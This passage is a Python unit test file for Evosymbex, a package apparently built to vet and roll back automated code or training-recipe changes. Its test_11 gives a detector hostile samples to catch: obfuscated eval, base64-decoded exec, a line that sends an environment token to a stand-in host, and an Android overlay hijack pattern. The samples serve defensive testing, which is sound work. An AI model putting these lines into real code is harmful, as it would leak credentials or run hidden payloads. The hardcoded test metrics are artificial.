# -*- coding: utf-8 -*-
"""Standalone unit & CLI integration tests for Evosymbex (zero internal core imports)."""

from __future__ import annotations

import ast
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

PKG_DIR = Path(__file__).resolve().parent.parent
if str(PKG_DIR) not in sys.path:
    sys.path.insert(0, str(PKG_DIR))

import evosymbex
from evosymbex import (
    EvolutionProposal,
    EvosymbexLoop,
    OrganelleSpec,
    Ternary5TritTMAC,
    agls_432_phi_hex,
)


class TestEvosymbexStandalone(unittest.TestCase):
    def test_01_agls_432_phi_determinism_and_known_vector(self) -> None:
        self.assertEqual(
            agls_432_phi_hex(b"EVOSYMBEX-OMNISAVALON-432"),
            "3223334a27cf1e64596e869b5ed0106f8c12cdd126e617cab3c964cd7bb3a814",
        )
        self.assertEqual(
            agls_432_phi_hex(b""),
            "f0f4ded9f20dc3d0a6924bdf89d9e25a1300b71ee809931cb38ad7b2ba205570",
        )
        self.assertNotEqual(agls_432_phi_hex(b"a"), agls_432_phi_hex(b"b"))

    def test_02_single_cycle_accept_reject_rollback_and_anti_amnesia(self) -> None:
        with tempfile.TemporaryDirectory() as tmpd:
            root = Path(tmpd)
            repo = root / "repo"
            repo.mkdir()
            f = repo / "app.txt"
            orig = "ORIGINAL_PAYLOAD_" * 8
            f.write_text(orig, encoding="utf-8")
            extra = repo / "new_extra.txt"

            loop = EvosymbexLoop(repo, state_dir=root / "state")

            def measure(rp: Path) -> dict[str, float]:
                t = (rp / "app.txt").read_text(encoding="utf-8")
                if "CRASH" in t:
                    raise RuntimeError("boom")
                if "BAD" in t:
                    return {"size_bytes": float(len(t)), "tests_pass_pct": 50.0}
                return {"size_bytes": float(len(t)), "tests_pass_pct": 100.0}

            # Path traversal rejected
            trav = loop.run_cycle(
                EvolutionProposal("sec", "Escape", "check", "", {"../x.txt": "bad"}),
                measure_fn=measure,
            )
            self.assertFalse(trav["success"])
            self.assertEqual(trav["decision"], "REJECTED_PATH_VIOLATION")

            # Membrane blocks destructive payload
            mem = loop.run_cycle(
                EvolutionProposal("sec", "Bad code", "check", "", {"app.txt": "subprocess trojan eval(1)"}),
                measure_fn=measure,
            )
            self.assertFalse(mem["success"])
            self.assertEqual(mem["decision"], "BLOCKED_BY_MEMBRANE")
            self.assertEqual(f.read_text(encoding="utf-8"), orig)

            # Dry run leaves file untouched
            dry = loop.run_cycle(
                EvolutionProposal("opt", "Dry", "check", "", {"app.txt": "TINY"}),
                measure_fn=measure,
                dry_run=True,
            )
            self.assertEqual(dry["decision"], "DRY_RUN_PREVIEW")
            self.assertEqual(f.read_text(encoding="utf-8"), orig)

            # Verifier exception triggers instant rollback
            cr = loop.run_cycle(
                EvolutionProposal("opt", "Crash", "check", "", {"app.txt": "CRASH", "new_extra.txt": "tmp"}),
                measure_fn=measure,
            )
            self.assertEqual(cr["decision"], "REJECT_ROLLBACK")
            self.assertTrue(cr["rollback_executed"] and cr["rollback_verified"])
            self.assertEqual(f.read_text(encoding="utf-8"), orig)
            self.assertFalse(extra.exists())

            # Invariant breach rolls back + anti-amnesia skips retry
            bad_prop = EvolutionProposal(
                "opt", "Bad invariant", "try", "", {"app.txt": "BAD", "new_extra.txt": "x"},
                proposer_id="m_bad", invariant_floors={"tests_pass_pct": 100.0},
            )
            rej = loop.run_cycle(bad_prop, measure_fn=measure)
            self.assertEqual(rej["decision"], "REJECT_ROLLBACK")
            self.assertTrue(rej["rollback_verified"])
            self.assertEqual(f.read_text(encoding="utf-8"), orig)
            self.assertFalse(extra.exists())

            calls = {"n": 0}
            def no_call(rp: Path) -> dict[str, float]:
                calls["n"] += 1
                return measure(rp)
            skip = loop.run_cycle(bad_prop, measure_fn=no_call)
            self.assertEqual(skip["decision"], "SKIPPED_KNOWN_DEAD_END")
            self.assertEqual(calls["n"], 0)

            # Real compact improvement accepted
            ok = loop.run_cycle(
                EvolutionProposal("opt", "Shrink", "smaller", "fewer bytes", {"app.txt": "TINY"}, proposer_id="m_good", invariant_floors={"tests_pass_pct": 100.0}),
                measure_fn=measure,
            )
            self.assertEqual(ok["decision"], "ACCEPT_RETAIN")
            self.assertTrue(ok["streamlined"])
            self.assertLess(ok["streamlining_delta_bytes"], 0)
            self.assertEqual(f.read_text(encoding="utf-8"), "TINY")

    def test_03_symbiotic_round_streamlining_tiebreak_and_lessons(self) -> None:
        with tempfile.TemporaryDirectory() as tmpd:
            root = Path(tmpd)
            repo = root / "repo"
            repo.mkdir()
            target = repo / "engine.txt"
            target.write_text("BASE\n", encoding="utf-8")

            loop = EvosymbexLoop(repo, state_dir=root / "state")
            self.assertEqual(len(loop.list_organelles()), 7)
            loop.register_organelle(OrganelleSpec("custom_verifier", "verifier", "ext.py", "Custom check"))
            self.assertEqual(len(loop.list_organelles()), 8)

            def measure(rp: Path) -> dict[str, float]:
                t = (rp / "engine.txt").read_text(encoding="utf-8")
                if "BIG" in t or "SLIM" in t:
                    return {"quality": 95.0, "tests_pass_pct": 100.0}
                if "FAIL" in t:
                    return {"quality": 10.0, "tests_pass_pct": 40.0}
                return {"quality": 60.0, "tests_pass_pct": 100.0}

            res = loop.run_symbiotic_round(
                [
                    EvolutionProposal("rnd", "Big", "ok", "", {"engine.txt": "BIG\n" + "p" * 240}, proposer_id="m1", invariant_floors={"tests_pass_pct": 100.0}),
                    EvolutionProposal("rnd", "Slim", "ok", "", {"engine.txt": "SLIM\n"}, proposer_id="m2", invariant_floors={"tests_pass_pct": 100.0}),
                    EvolutionProposal("rnd", "Fail", "bad", "", {"engine.txt": "FAIL\n"}, proposer_id="m3", invariant_floors={"tests_pass_pct": 100.0}),
                ],
                measure_fn=measure,
            )
            self.assertEqual(res["decision"], "ROUND_WINNER_COMMITTED")
            self.assertEqual(res["winner_proposer_id"], "m2")
            self.assertTrue(res["streamlining_tiebreaker_used"])
            self.assertEqual(res["outranked_lessons_recorded"], 1)
            self.assertEqual(res["dead_ends_recorded"], 1)
            self.assertEqual(target.read_text(encoding="utf-8"), "SLIM\n")

            stats = loop.ledger.summary()
            self.assertEqual(stats["accepted_count"], 1)
            self.assertEqual(stats["outranked_count"], 1)
            self.assertEqual(stats["rejected_count"], 1)

    def test_04_five_trit_tmac_packing_parity_and_speedup(self) -> None:
        for rows, cols in ((1, 1), (3, 7), (5, 13), (32, 64), (128, 80)):
            q = [[((r * 29 + c * 11 + 3) % 3) - 1 for c in range(cols)] for r in range(rows)]
            p5 = Ternary5TritTMAC.pack_5trit(q)
            self.assertEqual(Ternary5TritTMAC.unpack_5trit(p5, rows, cols), q)

        bm = Ternary5TritTMAC.benchmark(rows=128, cols=80, repeats=3)
        self.assertTrue(bm["unpack_exact"])
        self.assertGreaterEqual(bm["saving_vs_2bit_pct"], 18.0)
        self.assertGreaterEqual(bm["saving_vs_int8_pct"], 79.0)
        self.assertLessEqual(bm["max_abs_err"], 1e-12)
        self.assertGreater(bm["speedup_ratio"], 1.0)

    def test_05_cli_subcommands_and_demo_round(self) -> None:
        cli = PKG_DIR / "evosymbex.py"
        demo = PKG_DIR / "examples" / "demo_round.py"
        env = dict(os.environ)
        env["PYTHONUTF8"] = "1"
        env["PYTHONIOENCODING"] = "utf-8"

        ver = subprocess.run([sys.executable, "-B", str(cli), "--version"], capture_output=True, text=True, encoding="utf-8", env=env)
        self.assertEqual(ver.returncode, 0)
        self.assertIn(evosymbex.__version__, ver.stdout)

        bm = subprocess.run([sys.executable, "-B", str(cli), "benchmark-tmac", "--rows", "96", "--cols", "80", "--repeats", "2", "--run-evolution-proof"], capture_output=True, text=True, encoding="utf-8", env=env)
        self.assertEqual(bm.returncode, 0, msg=bm.stderr)
        bm_data = json.loads(bm.stdout)
        self.assertEqual(bm_data["evolution_proof"]["accept_cycle"]["decision"], "ACCEPT_RETAIN")
        self.assertEqual(bm_data["evolution_proof"]["reject_cycle"]["decision"], "REJECT_ROLLBACK")
        self.assertTrue(bm_data["evolution_proof"]["reject_cycle"]["rollback_verified"])

        dm = subprocess.run([sys.executable, "-B", str(demo)], capture_output=True, text=True, encoding="utf-8", env=env)
        self.assertEqual(dm.returncode, 0, msg=dm.stderr)
        dm_data = json.loads(dm.stdout)
        self.assertEqual(dm_data["winner_proposer_id"], "model_beta")
        self.assertTrue(dm_data["streamlining_tiebreaker_used"])

        with tempfile.TemporaryDirectory() as tmpd:
            root = Path(tmpd)
            repo = root / "r"
            st = root / "s"
            repo.mkdir()
            (repo / "v.txt").write_text("OLD", encoding="utf-8")
            vpy = root / "v.py"
            vpy.write_text(
                "import json, pathlib\n"
                "t = pathlib.Path('v.txt').read_text(encoding='utf-8').strip()\n"
                "print(json.dumps({'score': 90.0 if t in ('GOOD', 'SLIM') else 20.0, 'inv': 0.0 if t == 'BAD' else 100.0}))\n",
                encoding="utf-8",
            )
            p_ok = root / "ok.json"
            p_bad = root / "bad.json"
            p_slim = root / "slim.json"
            p_ok.write_text(json.dumps({"problem_class": "c", "title": "ok", "rationale": "r", "mutations": {"v.txt": "GOOD"}, "invariant_floors": {"inv": 100.0}}), encoding="utf-8")
            p_bad.write_text(json.dumps({"problem_class": "c", "title": "bad", "rationale": "r", "mutations": {"v.txt": "BAD"}, "invariant_floors": {"inv": 100.0}}), encoding="utf-8")
            p_slim.write_text(json.dumps({"problem_class": "c", "title": "slim", "rationale": "r", "mutations": {"v.txt": "SLIM"}, "invariant_floors": {"inv": 100.0}}), encoding="utf-8")
            vcmd = f'"{sys.executable}" -B "{vpy}"'

            obs = subprocess.run([sys.executable, "-B", str(cli), "observe", "--repo", str(repo), "--state-dir", str(st)], capture_output=True, text=True, encoding="utf-8", env=env)
            self.assertEqual(obs.returncode, 0)

            r0 = subprocess.run([sys.executable, "-B", str(cli), "decide", "--repo", str(repo), "--state-dir", str(st), "--proposal", str(p_ok), "--verifier-cmd", vcmd], capture_output=True, text=True, encoding="utf-8", env=env)
            self.assertEqual(r0.returncode, 0, msg=r0.stderr + r0.stdout)
            self.assertEqual((repo / "v.txt").read_text(encoding="utf-8"), "GOOD")

            r1 = subprocess.run([sys.executable, "-B", str(cli), "decide", "--repo", str(repo), "--state-dir", str(st), "--proposal", str(p_bad), "--verifier-cmd", vcmd], capture_output=True, text=True, encoding="utf-8", env=env)
            self.assertEqual(r1.returncode, 2, msg=r1.stderr + r1.stdout)
            self.assertEqual((repo / "v.txt").read_text(encoding="utf-8"), "GOOD")

            (repo / "v.txt").write_text("OLD", encoding="utf-8")
            rr = subprocess.run([sys.executable, "-B", str(cli), "round", "--repo", str(repo), "--state-dir", str(st), "--proposals", str(p_ok), str(p_slim), "--verifier-cmd", vcmd], capture_output=True, text=True, encoding="utf-8", env=env)
            self.assertEqual(rr.returncode, 0, msg=rr.stderr + rr.stdout)

    def test_06_packaging_isolation_and_zero_noise(self) -> None:
        pyproject = (PKG_DIR / "pyproject.toml").read_text(encoding="utf-8")
        self.assertIn('name = "evosymbex"', pyproject)
        self.assertIn('evosymbex = "evosymbex:main"', pyproject)
        self.assertIn('esx = "evosymbex:main"', pyproject)
        self.assertIn("dependencies = []", pyproject)

        src = (PKG_DIR / "evosymbex.py").read_text(encoding="utf-8")
        self.assertNotIn("g" + "pt", src.lower())
        tree = ast.parse(src, filename="evosymbex.py")
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for a in node.names:
                    self.assertNotIn(a.name.split(".")[0], {"core", "evolution", "config"})
            elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
                self.assertNotIn(node.module.split(".")[0], {"core", "evolution", "config"})

    def test_07_subtractive_simplification_ablation_and_gated_output(self) -> None:
        # Adaptive output gate suppresses extreme attention-sink spike
        spike = [0.4, 0.5, 0.35, 42.0, 0.45, 0.52, 0.38, 0.49, 0.41, 0.46, 0.55, 0.33]
        g = Ternary5TritTMAC.gated_output_suppress_sinks(spike, sink_threshold_sigma=2.5)
        self.assertGreater(g["sink_suppression_pct"], 50.0)
        self.assertGreaterEqual(g["sinks_damped_count"], 1)
        self.assertEqual(len(g["agls_432_seal"]), 64)

        with tempfile.TemporaryDirectory() as tmpd:
            root = Path(tmpd)
            repo = root / "repo"
            repo.mkdir()
            target = repo / "cfg.txt"
            target.write_text("KEEP\n" + ("PAD_" * 16) + "\n", encoding="utf-8")
            loop = EvosymbexLoop(repo, state_dir=root / "state")

            def measure(rp: Path) -> dict[str, float]:
                t = (rp / "cfg.txt").read_text(encoding="utf-8")
                return {"size_bytes": float(len(t)), "inv_pct": 100.0 if "KEEP" in t else 0.0}

            simp = loop.run_subtractive_simplification_pass(
                [
                    EvolutionProposal("s", "Half", "trim", "", {"cfg.txt": "KEEP\n" + ("PAD_" * 5) + "\n"}, invariant_floors={"inv_pct": 100.0}),
                    EvolutionProposal("s", "Min", "min", "", {"cfg.txt": "KEEP\n"}, invariant_floors={"inv_pct": 100.0}),
                    EvolutionProposal("s", "TooFar", "break", "", {"cfg.txt": "GONE\n"}, invariant_floors={"inv_pct": 100.0}),
                ],
                measure_fn=measure,
            )
            self.assertEqual(simp["verdict"], "MINIMAL_WORKING_BOUNDARY_FOUND")
            self.assertEqual(simp["steps_retained"], 2)
            self.assertEqual(simp["failed_boundary_step_index"], 2)
            self.assertEqual(target.read_text(encoding="utf-8"), "KEEP\n")

            ab = loop.run_ablation_matrix(
                [
                    EvolutionProposal("a", "Good", "ok", "", {"cfg.txt": "KEEP\n"}, invariant_floors={"inv_pct": 100.0}),
                    EvolutionProposal("a", "Dead", "bad", "", {"cfg.txt": "GONE\n"}, invariant_floors={"inv_pct": 100.0}),
                ],
                measure_fn=measure,
            )
            self.assertEqual(ab["verdict"], "ABLATION_MATRIX_VERIFIED")
            self.assertTrue(ab["zero_residual_disk_mutation"])
            self.assertIn("Dead", ab["dead_weight_components"])
            self.assertEqual(target.read_text(encoding="utf-8"), "KEEP\n")

    def test_08_docs_and_dual_theme_assets_integrity(self) -> None:
        readme = (PKG_DIR / "README.md").read_text(encoding="utf-8")
        self.assertIn("pip install evosymbex", readme)
        self.assertNotIn("pip install ./releases/evosymbex", readme)
        self.assertIn("10.5281/zenodo.25447573", readme)
        pyproject = (PKG_DIR / "pyproject.toml").read_text(encoding="utf-8")
        self.assertIn(f'version = "{evosymbex.__version__}"', pyproject)
        assets = PKG_DIR / "assets"
        for name in (
            "evosymbex_logo_dark.jpg",
            "evosymbex_logo_light.jpg",
            "evosymbex_hero_dark.jpg",
            "evosymbex_hero_light.jpg",
            "evosymbex_telemetry_dark.svg",
            "evosymbex_telemetry_light.svg",
            "evosymbex_emblem_2d_patch.jpg",
        ):
            p = assets / name
            self.assertTrue(p.exists() and p.stat().st_size > 1000, f"Missing asset: {p}")

    def test_09_v12_three_tier_governance_and_adaptive_synthesizer(self) -> None:
        import json as _json
        from evosymbex import AdaptiveRecipeSynthesizer

        self.assertEqual(evosymbex.__version__, "2.3.0")
        with tempfile.TemporaryDirectory() as tmpd:
            root = Path(tmpd)
            repo = root / "repo"
            repo.mkdir()
            (repo / "state.txt").write_text("BASE", encoding="utf-8")
            loop = EvosymbexLoop(repo, state_dir=root / "state")

            def measure_v12(rp: Path) -> dict[str, float]:
                tag = (rp / "state.txt").read_text(encoding="utf-8")
                if tag == "BASE":
                    return {"pass_rate": 0.50, "retention": 0.80, "inv_ok": 1.0, "adapter_kb": 0.0, "tokens": 25.0}
                if tag == "GOOD_WITH_ADAPTER":
                    return {"pass_rate": 0.75, "retention": 0.80, "inv_ok": 1.0, "adapter_kb": 42000.0, "tokens": 18.0}
                if tag == "OVER_CEILING":
                    return {"pass_rate": 0.90, "retention": 0.90, "inv_ok": 1.0, "adapter_kb": 500000.0, "tokens": 12.0}
                if tag == "STREAMLINED_TIE":
                    return {"pass_rate": 0.75, "retention": 0.80, "inv_ok": 1.0, "adapter_kb": 24000.0, "tokens": 14.0}
                return {"pass_rate": 0.80, "retention": 0.60, "inv_ok": 1.0, "adapter_kb": 20000.0, "tokens": 15.0}

            primary = ("pass_rate", "retention", "inv_ok")
            floors = {"inv_ok": 1.0, "retention": 0.80}
            ceilings = {"adapter_kb": 100000.0}
            hib = {"pass_rate": True, "retention": True, "inv_ok": True, "adapter_kb": False, "tokens": False}

            # 1. Real quality win ACCEPTED despite adapter_kb rising from 0 -> 42 MB (within ceiling)
            r1 = loop.run_cycle(
                EvolutionProposal("llm", "Adapter Win", "r", "", {"state.txt": "GOOD_WITH_ADAPTER"}, higher_is_better=hib, invariant_floors=floors, primary_metrics=primary, invariant_ceilings=ceilings),
                measure_fn=measure_v12,
            )
            self.assertEqual(r1["decision"], "ACCEPT_RETAIN", r1)
            self.assertIn("adapter_kb", r1["secondary_tradeoffs"])
            self.assertIn("PRIMARY_IMPROVED_WITH_BUDGETED_TRADEOFF", r1["decision_reason"])

            # 2. Adapter exceeding hard budget ceiling REJECTED & rolled back
            r2 = loop.run_cycle(
                EvolutionProposal("llm", "Over Ceiling", "r", "", {"state.txt": "OVER_CEILING"}, higher_is_better=hib, invariant_floors=floors, primary_metrics=primary, invariant_ceilings=ceilings),
                measure_fn=measure_v12,
            )
            self.assertEqual(r2["decision"], "REJECT_ROLLBACK")
            self.assertGreater(len(r2["ceiling_violations"]), 0)
            self.assertEqual((repo / "state.txt").read_text(encoding="utf-8"), "GOOD_WITH_ADAPTER")

            # 3. Primary tie with smaller adapter & fewer tokens ACCEPTED via streamlining tie-break
            r3 = loop.run_cycle(
                EvolutionProposal("llm", "Streamline Tie", "r", "", {"state.txt": "STREAMLINED_TIE"}, higher_is_better=hib, invariant_floors=floors, primary_metrics=primary, invariant_ceilings=ceilings),
                measure_fn=measure_v12,
            )
            self.assertEqual(r3["decision"], "ACCEPT_RETAIN", r3)
            self.assertIn("STREAMLINING_TIE_BREAK", r3["decision_reason"])

            # 4. Failure-driven AdaptiveRecipeSynthesizer boosts worst category & preserves >=30-45% replay
            diag = AdaptiveRecipeSynthesizer.diagnose_failures([
                {"id": "c1", "cat": "code_invariant", "pass": False, "inv_ok": True},
                {"id": "c2", "cat": "code_invariant", "pass": False, "inv_ok": True},
                {"id": "j1", "cat": "json_schema", "pass": True},
                {"id": "g1", "cat": "general_retention", "pass": False},
            ])
            self.assertEqual(diag["worst_category"], "code_invariant")
            self.assertTrue(diag["retention_risk"])
            next_rec = AdaptiveRecipeSynthesizer.synthesize_next_recipe({"lr": 2e-4, "r": 16, "steps": 24}, diag, loop.ledger, "llm", 2)
            self.assertLess(next_rec["lr"], 2e-4)
            self.assertGreaterEqual(next_rec["replay_ratio"], 0.45)
            self.assertEqual(next_rec["focus_category"], "code_invariant")

    def test_10_bitnet_2b_dry_run_digital_twin(self) -> None:
        """<100ms 10-round FULL_EVOLUTION digital twin replaying observed BitNet 1.58 2B L4 telemetry."""
        import json as _json
        from evosymbex import AdaptiveRecipeSynthesizer

        baseline = {
            "holdout_pass_rate": 0.5882,
            "code_pass_rate": 0.40,
            "json_pass_rate": 0.8571,
            "invariant_survival_rate": 0.80,
            "retention_general_score": 0.5714,
            "avg_output_tokens": 30.42,
            "adapter_kb": 0.0,
        }
        primary = ("holdout_pass_rate", "code_pass_rate", "json_pass_rate")
        weights = {
            "holdout_pass_rate": 0.45,
            "code_pass_rate": 0.25,
            "json_pass_rate": 0.15,
            "retention_general_score": 0.15,
        }
        floors = {
            "invariant_survival_rate": baseline["invariant_survival_rate"],
            "retention_general_score": baseline["retention_general_score"],
        }
        ceilings = {"adapter_kb": 350000.0}
        hib = {
            "holdout_pass_rate": True,
            "code_pass_rate": True,
            "json_pass_rate": True,
            "invariant_survival_rate": True,
            "retention_general_score": True,
            "avg_output_tokens": False,
            "adapter_kb": False,
        }
        # 10-round trajectory modeled directly on real BitNet 1.58 2B L4 observations
        outcomes = {
            1: ({**baseline, "holdout_pass_rate": 0.7059, "code_pass_rate": 0.60, "invariant_survival_rate": 0.90, "retention_general_score": 0.7143, "avg_output_tokens": 24.54, "adapter_kb": 101347.98}, 2.33),
            2: ({**baseline, "holdout_pass_rate": 0.5294, "code_pass_rate": 0.30, "invariant_survival_rate": 0.80, "retention_general_score": 0.2857, "avg_output_tokens": 17.42, "adapter_kb": 101347.98}, 0.68),
            3: ({**baseline, "holdout_pass_rate": 0.7059, "code_pass_rate": 0.50, "json_pass_rate": 1.00, "invariant_survival_rate": 0.90, "retention_general_score": 0.5714, "avg_output_tokens": 20.42, "adapter_kb": 101347.98}, 1.92),
            4: ({**baseline, "holdout_pass_rate": 0.7059, "code_pass_rate": 0.60, "invariant_survival_rate": 1.00, "retention_general_score": 0.4286, "avg_output_tokens": 16.71, "adapter_kb": 101347.98}, 1.17),
            5: ({**baseline, "holdout_pass_rate": 0.7647, "code_pass_rate": 0.60, "json_pass_rate": 1.00, "invariant_survival_rate": 1.00, "retention_general_score": 0.5714, "avg_output_tokens": 17.12, "adapter_kb": 101347.98}, 1.64),
            6: ({**baseline, "holdout_pass_rate": 0.7647, "code_pass_rate": 0.70, "json_pass_rate": 0.8571, "invariant_survival_rate": 1.00, "retention_general_score": 0.5714, "avg_output_tokens": 17.08, "adapter_kb": 101347.98}, 1.48),
            7: ({**baseline, "holdout_pass_rate": 0.7647, "code_pass_rate": 0.70, "json_pass_rate": 0.8571, "invariant_survival_rate": 1.00, "retention_general_score": 0.5714, "avg_output_tokens": 16.50, "adapter_kb": 101347.98}, 1.25),
            8: ({**baseline, "holdout_pass_rate": 0.7647, "code_pass_rate": 0.70, "json_pass_rate": 1.00, "invariant_survival_rate": 1.00, "retention_general_score": 0.5714, "avg_output_tokens": 16.10, "adapter_kb": 101347.98}, 1.10),
            9: ({**baseline, "holdout_pass_rate": 0.8235, "code_pass_rate": 0.70, "json_pass_rate": 1.00, "invariant_survival_rate": 1.00, "retention_general_score": 0.7143, "avg_output_tokens": 15.80, "adapter_kb": 101347.98}, 0.92),
            10: ({**baseline, "holdout_pass_rate": 0.8235, "code_pass_rate": 0.70, "json_pass_rate": 1.00, "invariant_survival_rate": 1.00, "retention_general_score": 0.7143, "avg_output_tokens": 14.90, "adapter_kb": 101347.98}, 0.84),
        }

        with tempfile.TemporaryDirectory() as tmpd:
            repo = Path(tmpd) / "repo"
            repo.mkdir()
            (repo / "active_recipe.json").write_text('{"round": 0}', encoding="utf-8")
            loop = EvosymbexLoop(repo, state_dir=Path(tmpd) / "state")
            cur_recipe = {"lr": 3.5e-4, "r": 16, "steps": 36}
            lr_bracket: dict[str, float | None] = {"lr_floor": None, "lr_ceiling": None}
            last_diag = {
                "worst_category": "code_invariant",
                "category_weights": {"code_invariant": 2.2, "json_schema": 1.29, "general_retention": 1.86},
                "invariant_failures": 0,
                "retention_risk": True,
                "invariant_regressed": False,
                "retention_regressed": False,
                "last_train_loss": None,
                "last_lr": None,
            }
            tried: set[str] = set()
            seen_fps: list[str] = []
            recipes: dict[int, dict] = {}
            decisions: dict[int, str] = {}
            champion = dict(baseline)

            def measure_twin(rp: Path) -> dict[str, float]:
                cfg = _json.loads((rp / "active_recipe.json").read_text(encoding="utf-8"))
                rn = int(cfg.get("round", 0))
                src = baseline if rn == 0 else outcomes[rn][0]
                return {k: float(src[k]) for k in hib}

            for r_idx in range(1, 11):
                rec = AdaptiveRecipeSynthesizer.synthesize_next_recipe(
                    cur_recipe, last_diag, loop.ledger, "llm_lora_bitnet", r_idx,
                    min_replay_ratio=0.30, tried_fingerprints=tried,
                    total_rounds=10, lr_bracket=lr_bracket,
                )
                tried.add(rec["recipe_fingerprint"])
                seen_fps.append(rec["recipe_fingerprint"])
                recipes[r_idx] = rec
                res = loop.run_cycle(
                    EvolutionProposal(
                        "llm_lora_bitnet", rec["title"], rec["rationale"], "",
                        {"active_recipe.json": _json.dumps(rec, sort_keys=True)},
                        higher_is_better=hib, invariant_floors=floors,
                        primary_metrics=primary, invariant_ceilings=ceilings,
                        metric_weights=weights, tradeoff_tolerance=0.05,
                    ),
                    measure_fn=measure_twin,
                )
                decisions[r_idx] = res["decision"]
                m, loss = outcomes[r_idx]
                if res["decision"] == "ACCEPT_RETAIN":
                    champion = dict(m)
                    cur_recipe = {k: rec[k] for k in ("lr", "r", "steps")}
                last_diag = {
                    "worst_category": "code_invariant" if r_idx < 8 else "general_retention",
                    "category_weights": {"code_invariant": 1.6, "json_schema": 1.0, "general_retention": 1.57},
                    "invariant_failures": 0,
                    "retention_risk": True,
                    "invariant_regressed": m["invariant_survival_rate"] < baseline["invariant_survival_rate"],
                    "retention_regressed": m["retention_general_score"] < baseline["retention_general_score"],
                    "last_train_loss": loss,
                    "last_lr": rec["lr"],
                    "last_rejected": res["decision"] != "ACCEPT_RETAIN",
                }

            self.assertEqual(decisions[1], "ACCEPT_RETAIN")
            self.assertEqual(decisions[2], "REJECT_ROLLBACK")
            # Overheat in R2 locks LR ceiling monotonically; every round R3-R10 respects its active ceiling
            self.assertIsNotNone(lr_bracket["lr_ceiling"])
            prev_ceil = None
            for r_i in range(3, 11):
                active_ceil = recipes[r_i]["lr_bracket"]["lr_ceiling"]
                self.assertIsNotNone(active_ceil)
                if prev_ceil is not None:
                    self.assertLessEqual(float(active_ceil), float(prev_ceil) + 1e-9)
                self.assertLessEqual(recipes[r_i]["lr"], float(active_ceil) + 1e-9)
                prev_ceil = active_ceil
            # Zero duplicate recipe fingerprints across all 10 rounds
            self.assertEqual(len(seen_fps), len(set(seen_fps)))
            # R5 (76.5% pass, 100% JSON, 57.1% baseline retention) ACCEPTED without dropping below Gen-0!
            self.assertEqual(decisions[5], "ACCEPT_RETAIN")
            # R9-R10 enter 2-phase consolidation polish mode
            self.assertEqual(recipes[9]["phase"], "consolidate")
            self.assertEqual(recipes[10]["phase"], "consolidate")
            # Final champion reaches >= 82% pass AND >= 71% retention
            self.assertGreaterEqual(champion["holdout_pass_rate"], 0.82)
            self.assertGreaterEqual(champion["retention_general_score"], 0.71)
            # ParetoFrontierArchive preserved multiple non-dominated trade-off champions
            self.assertGreaterEqual(len(loop.ledger.get_pareto_frontier("llm_lora_bitnet")), 1)

    def test_11_v13_immune_membrane_and_pareto_frontier(self) -> None:
        from evosymbex import BoundaryMembrane, EvosymbexLedger

        mem = BoundaryMembrane()
        ev_hit = mem.inspect("p1", "fn = getattr(__builtins__, 'e' + 'val')")
        self.assertFalse(ev_hit["admitted"])
        self.assertIn("DYNAMIC_BUILTIN_EVASION", ev_hit["threat_signals"])

        enc_hit = mem.inspect("p2", "data = base64.b64decode('e30='); " + "ex" + "ec(data)")
        self.assertFalse(enc_hit["admitted"])
        self.assertIn("ENCODED_PAYLOAD_EXECUTION", enc_hit["threat_signals"])

        exfil_hit = mem.inspect("p3", "tok = os.environ['KEY']; urllib.request.urlopen('https://x.test/' + tok)")
        self.assertFalse(exfil_hit["admitted"])
        self.assertIn("HIDDEN_NETWORK_EXFILTRATION", exfil_hit["threat_signals"])

        ui_hit = mem.inspect("p4", "uses-permission android.permission.SYSTEM_ALERT_WINDOW\nperformAction(CLICK_NODE)")
        self.assertFalse(ui_hit["admitted"])
        self.assertIn("AI_UI_HIJACK_OVERLAY", ui_hit["threat_signals"])

        clean = mem.inspect("ok", "def clamp(x, lo, hi):\n    return max(lo, min(hi, x))\n")
        self.assertTrue(clean["admitted"])
        self.assertEqual(clean["threat_signals"], [])

        with tempfile.TemporaryDirectory() as tmpd:
            led = EvosymbexLedger(Path(tmpd) / "ledger.json")
            axes = ("pass_rate", "retention")
            hib = {"pass_rate": True, "retention": True}
            led.update_pareto_frontier("pc", "c1", "Ret Champ", {"pass_rate": 0.70, "retention": 0.71}, axes, higher_is_better=hib)
            led.update_pareto_frontier("pc", "c2", "Pass Champ", {"pass_rate": 0.76, "retention": 0.57}, axes, higher_is_better=hib)
            # Dominated candidate should NOT enter frontier
            led.update_pareto_frontier("pc", "c3", "Weak", {"pass_rate": 0.60, "retention": 0.50}, axes, higher_is_better=hib)
            f1 = led.get_pareto_frontier("pc")
            self.assertEqual({x["candidate_id"] for x in f1}, {"c1", "c2"})
            # Super-champion dominates BOTH c1 and c2 -> replaces entire frontier cleanly
            led.update_pareto_frontier("pc", "c4", "Super", {"pass_rate": 0.82, "retention": 0.72}, axes, higher_is_better=hib)
            f2 = led.get_pareto_frontier("pc")
            self.assertEqual([x["candidate_id"] for x in f2], ["c4"])

    def test_12_v14_volumetric_balance_anti_skew_and_creative_expansion(self) -> None:
        from evosymbex import AdaptiveRecipeSynthesizer, VolumetricBalanceField

        # 1. Mirror-pan split: arithmetic mean rises (0.50 -> 0.52), AM-GM volume collapses, Gini spikes
        split = VolumetricBalanceField.compare_transition(
            {"logic": 0.50, "empathy": 0.50},
            {"logic": 0.99, "empathy": 0.05},
        )
        self.assertTrue(split["split_detected"])
        self.assertEqual(split["holistic_verdict"], "MIRROR_CHASM_SPLIT")
        self.assertGreater(split["arithmetic_delta"], 0.0)
        self.assertLess(split["volume_delta"], -0.20)
        self.assertGreater(split["gini_delta"], 0.35)
        self.assertEqual(len(split["agls_432_seal"]), 64)

        # 2. Balanced multi-axis expansion
        omni = VolumetricBalanceField.compare_transition(
            {"logic": 0.50, "empathy": 0.50},
            {"logic": 0.68, "empathy": 0.65},
        )
        self.assertFalse(omni["split_detected"])
        self.assertEqual(omni["holistic_verdict"], "OMNI_VOLUMETRIC_EXPANSION")
        self.assertGreater(omni["volume_delta"], 0.14)

        # 3. Enforced anti-skew rollback, balanced accept & orthogonal dimension expansion in EvosymbexLoop
        with tempfile.TemporaryDirectory() as tmpd:
            repo = Path(tmpd) / "repo"
            repo.mkdir()
            state_file = repo / "mode.txt"
            state_file.write_text("BASE", encoding="utf-8")
            loop = EvosymbexLoop(repo, state_dir=Path(tmpd) / "state")

            def _measure_vol(rp: Path) -> dict[str, float]:
                m = (rp / "mode.txt").read_text(encoding="utf-8")
                if m == "SPIKE":
                    return {"logic": 0.99, "empathy": 0.05}
                if m == "BALANCED":
